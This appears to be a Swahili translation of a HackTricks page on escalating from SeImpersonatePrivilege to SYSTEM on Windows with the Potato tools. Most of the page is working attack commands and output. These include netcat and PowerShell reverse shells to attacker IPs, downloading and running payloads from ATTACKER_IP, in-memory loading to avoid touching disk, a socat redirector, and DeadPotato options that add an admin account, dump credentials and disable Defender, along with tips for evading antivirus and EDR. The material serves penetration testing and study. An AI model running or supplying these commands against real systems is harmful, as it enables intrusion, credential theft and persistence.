# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato haifanyi kazi** kwenye Windows Server 2019 na Windows 10 build 1809 na matoleo mapya zaidi. Hata hivyo, [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) zinaweza kutumika **kunufaika na haki zilezile na kupata ufikiaji wa kiwango cha `NT AUTHORITY\SYSTEM`**. [Makala haya ya blogu](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) yanaeleza kwa kina zana ya `PrintSpoofer`, inayoweza kutumiwa vibaya kutumia vibaya haki za uigaji kwenye vifaa vya Windows 10 na Server 2019 ambako JuicyPotato haifanyi kazi tena.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Njia mbadala ya kisasa inayodumishwa mara kwa mara mwaka 2024–2025 ni SigmaPotato (fork ya GodPotato) inayoongeza matumizi ya reflection ya in-memory/.NET na usaidizi mpana zaidi wa OS. Tazama matumizi ya haraka hapa chini na repo iliyo kwenye Marejeo.

Kurasa zinazohusiana kwa maelezo ya usuli na mbinu za mikono:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Mahitaji na mitego ya kawaida

Mbinu zote zifuatazo zinategemea kutumia vibaya huduma ya upendeleo inayoweza kufanya uigaji kutoka kwenye muktadha wenye mojawapo ya haki hizi:

- SeImpersonatePrivilege (inayotumika zaidi) au SeAssignPrimaryTokenPrivilege
- Kiwango cha juu cha integrity hakihitajiki ikiwa tokeni tayari ina SeImpersonatePrivilege (hali ya kawaida kwa akaunti nyingi za huduma kama vile IIS AppPool, MSSQL, n.k.)

Angalia haki kwa haraka:

```cmd
whoami /priv | findstr /i impersonate
```

Vidokezi vya kiutendaji:

- Ikiwa shell yako inaendeshwa chini ya token iliyozuiliwa isiyo na SeImpersonatePrivilege (jambo la kawaida kwa Local Service/Network Service katika baadhi ya miktadha), rejesha haki chaguomsingi za akaunti kwa kutumia FullPowers, kisha endesha Potato. Mfano: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Tokeni ya mchakato inaweza kuwa na haki chache kuliko tokeni nyingine ya akaunti hiyo hiyo ya huduma au kipindi cha kuingia. Katika baadhi ya usanidi, mteja wa named-pipe aliye katika kipindi hicho hicho anaweza kufichua tokeni tofauti yenye SeImpersonatePrivilege, lakini `RequiredPrivileges` iliyosanidiwa kwa huduma na `whoami /priv` hueleza vitu tofauti na havithibitishi kwamba tokeni hiyo inapatikana. Thibitisha tokeni halisi kabla ya kuzingatia njia ya uigaji wa utambulisho.
- PrintSpoofer inahitaji huduma ya Print Spooler iwe inaendeshwa na iweze kufikiwa kupitia endpoint ya ndani ya RPC (spoolss). Katika mazingira yaliyoimarishwa usalama ambamo Spooler imezimwa baada ya PrintNightmare, pendelea RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato inahitaji kisuluhishi cha OXID kinachoweza kufikiwa kwenye TCP/135. Ikiwa trafiki ya kutoka imezuiwa, tumia kielekezaji/kisambaza bandari (angalia mfano hapa chini). Kagua alama zinazoungwa mkono na build unayotumia.
- EfsPotato/SharpEfsPotato hutumia vibaya MS-EFSR; ikiwa pipe moja imezuiwa, jaribu pipe mbadala (lsarpc, efsrpc, samr, lsass, netlogon).
- Hitilafu 0x6d3 wakati wa RpcBindingSetAuthInfo kwa kawaida huashiria huduma ya uthibitishaji ya RPC isiyojulikana/isiyoungwa mkono; jaribu pipe/usafirishaji tofauti au hakikisha huduma lengwa inaendeshwa.
- Fork za “Kitchen-sink” kama DeadPotato hujumuisha moduli za ziada za payload (Mimikatz/SharpHound/Defender off) ambazo hugusa diski; tarajia utambuzi wa juu zaidi wa EDR ikilinganishwa na matoleo asilia mepesi.

## <span class="translation-source-anchor" id="quick-demo"></span>Onyesho la Haraka

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Vidokezo:
- Unaweza kutumia -i kuanzisha mchakato shirikishi kwenye dashibodi ya sasa, au -c kutekeleza amri ya mstari mmoja.
- Inahitaji huduma ya Spooler. Ikiwa imezimwa, hili litashindwa.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

Katika [matumizi ya mradi wa upstream](https://github.com/antonioCoco/RoguePotato#usage), `-e` hutoa amri, `-l` huchagua porti ya resolver ya ndani, na `-c` ya hiari huchagua CLSID. Ikiwa uanzishaji wa COM utaanzisha huduma ambayo njia ya faili yake inayoweza kutekelezwa tayari imebadilishwa, huduma hiyo inaweza kutekeleza amri yake iliyobadilishwa bila kutegemea uigaji wa tokeni; kagua usanidi wa huduma kabla ya kuhusisha utekelezaji wa SYSTEM ulioonekana na mbinu hii.

Ikiwa trafiki ya kutoka kwenye porti 135 imezuiwa, elekeza upya resolver ya OXID kupitia socat kwenye redirector yako:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato ni mbinu mpya zaidi ya matumizi mabaya ya COM iliyotolewa mwishoni mwa 2022, inayolenga huduma ya **PrintNotify** badala ya Spooler/BITS. Binary hii huunda instanshi ya seva ya COM ya PrintNotify, hubadilisha `IUnknown` halisi na ya bandia, kisha huanzisha callback yenye upendeleo kupitia `CreatePointerMoniker`. Huduma ya PrintNotify (inayoendeshwa kama **SYSTEM**) inapounganisha tena, mchakato huiga tokeni iliyorejeshwa na kuanzisha payload iliyotolewa ikiwa na upendeleo kamili.<sup>[[13]](#references)</sup>

Dokezo kuu za kiutendaji:

* Hufanya kazi kwenye Windows 10/11 na Windows Server 2012–2022 mradi tu huduma ya Print Workflow/PrintNotify iwe imesakinishwa (hupatikana hata Spooler ya zamani ikiwa imezimwa baada ya PrintNightmare).
* Inahitaji muktadha unaopiga simu uwe na **SeImpersonatePrivilege** (kawaida kwa akaunti za huduma za IIS APPPOOL, MSSQL na scheduled-task).
* Hukubali amri ya moja kwa moja au hali ya mwingiliano ili uweze kubaki ndani ya kiweko cha awali. Mfano:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Kwa kuwa inategemea COM pekee, haihitaji wasikilizaji wa named pipe wala redirector za nje, hivyo inakuwa mbadala wa moja kwa moja kwenye mashine ambazo Defender huzuia uunganishaji wa RPC wa RoguePotato.

Wavamizi kama Ink Dragon hutumia PrintNotifyPotato mara tu baada ya kupata RCE kupitia ViewState kwenye SharePoint ili kuhama kutoka kwa worker ya `w3wp.exe` hadi SYSTEM kabla ya kusakinisha ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Kidokezo: Ikiwa pipe moja itashindwa au EDR itaizuia, jaribu pipe nyingine zinazotumika:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Maelezo:
- Hufanya kazi kwenye Windows 8/8.1–11 na Server 2012–2022 iwapo SeImpersonatePrivilege ipo.
- Pata binary inayolingana na runtime iliyosakinishwa (kwa mfano, `GodPotato-NET4.exe` kwenye Server 2022 ya kisasa).
- Ikiwa primitive yako ya awali ya utekelezaji ni webshell/UI yenye muda mfupi wa kuisha, weka payload kama script na uiombe GodPotato iendeshe badala ya kutumia amri ndefu iliyoandikwa moja kwa moja.<sup>[[12]](#references)</sup>

Muundo wa haraka wa kuweka faili tayari kutoka kwenye webroot ya IIS inayoweza kuandikiwa:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![image](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato hutoa vibadala viwili vinavyolenga objekti za DCOM za huduma ambazo kwa chaguo-msingi hutumia RPC_C_IMP_LEVEL_IMPERSONATE. Jenga au tumia binaries zilizotolewa, kisha endesha amri yako:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (fork iliyosasishwa ya GodPotato)

SigmaPotato huongeza vipengele vya kisasa kama vile utekelezaji wa ndani ya kumbukumbu kupitia .NET reflection na msaidizi wa reverse shell wa PowerShell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Manufaa ya ziada katika matoleo ya 2024–2025 (v1.2.x):
- Chaguo la reverse shell lililojengewa ndani `--revshell` na kuondolewa kwa kikomo cha herufi 1024 cha PowerShell, ili uweze kutekeleza payload ndefu zinazokwepa AMSI mara moja.
- Sintaksia inayofaa kwa Reflection (`[SigmaPotato]::Main()`), pamoja na mbinu ya msingi ya kukwepa AV kupitia `VirtualAllocExNuma()` ili kupotosha heuristics rahisi.
- `SigmaPotatoCore.exe` tofauti iliyokusanywa dhidi ya .NET 2.0 kwa mazingira ya PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (uundaji upya wa GodPotato wa 2024 wenye moduli)

DeadPotato hudumisha mnyororo wa uigaji wa OXID/DCOM wa GodPotato lakini hujumuisha zana saidizi za baada ya unyonyaji, ili waendeshaji waweze kupata SYSTEM mara moja na kufanya persistence/ukusanyaji bila zana za ziada.<sup>[[15]](#references)</sup>

Moduli za kawaida (zote zinahitaji SeImpersonatePrivilege):

- `-cmd "<cmd>"` — anzisha amri yoyote kama SYSTEM.
- `-rev <ip:port>` — reverse shell ya haraka.
- `-newadmin user:pass` — unda akaunti ya msimamizi wa ndani kwa ajili ya persistence.
- `-mimi sam|lsa|all` — weka na endesha Mimikatz ili kutoa taarifa za kuingia (huandika kwenye diski, huonekana sana).
- `-sharphound` — endesha ukusanyaji wa SharpHound kama SYSTEM.
- `-defender off` — zima ulinzi wa wakati halisi wa Defender (huonekana sana).

Mifano ya amri za mstari mmoja:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Kwa kuwa inajumuisha binaries za ziada, tarajia alama nyingi zaidi za AV/EDR; tumia GodPotato/SigmaPotato ndogo zaidi wakati ufichaji ni muhimu.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [PrintSpoofer – Kutumia Vibaya Haki za Kujifanya Mtumiaji kwenye Windows 10 na Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Hakuna tena JuicyPotato? Hadithi ya zamani, karibu RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Rejesha haki chaguomsingi za tokeni kwa akaunti za huduma](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — Kuvuja kwa NTLM kwa WMP → NTFS junction hadi webroot RCE → FullPowers + GodPotato hadi SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — Macro ya LibreOffice → IIS webshell → GodPotato hadi SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Utafiti wa Check Point – Ndani ya Ink Dragon: Kufichua Mtandao wa Relay na Jinsi Operesheni ya Kisiri ya Kushambulia Inavyofanya Kazi](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – Uundaji upya wa GodPotato wenye moduli za post-ex zilizojengewa ndani](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
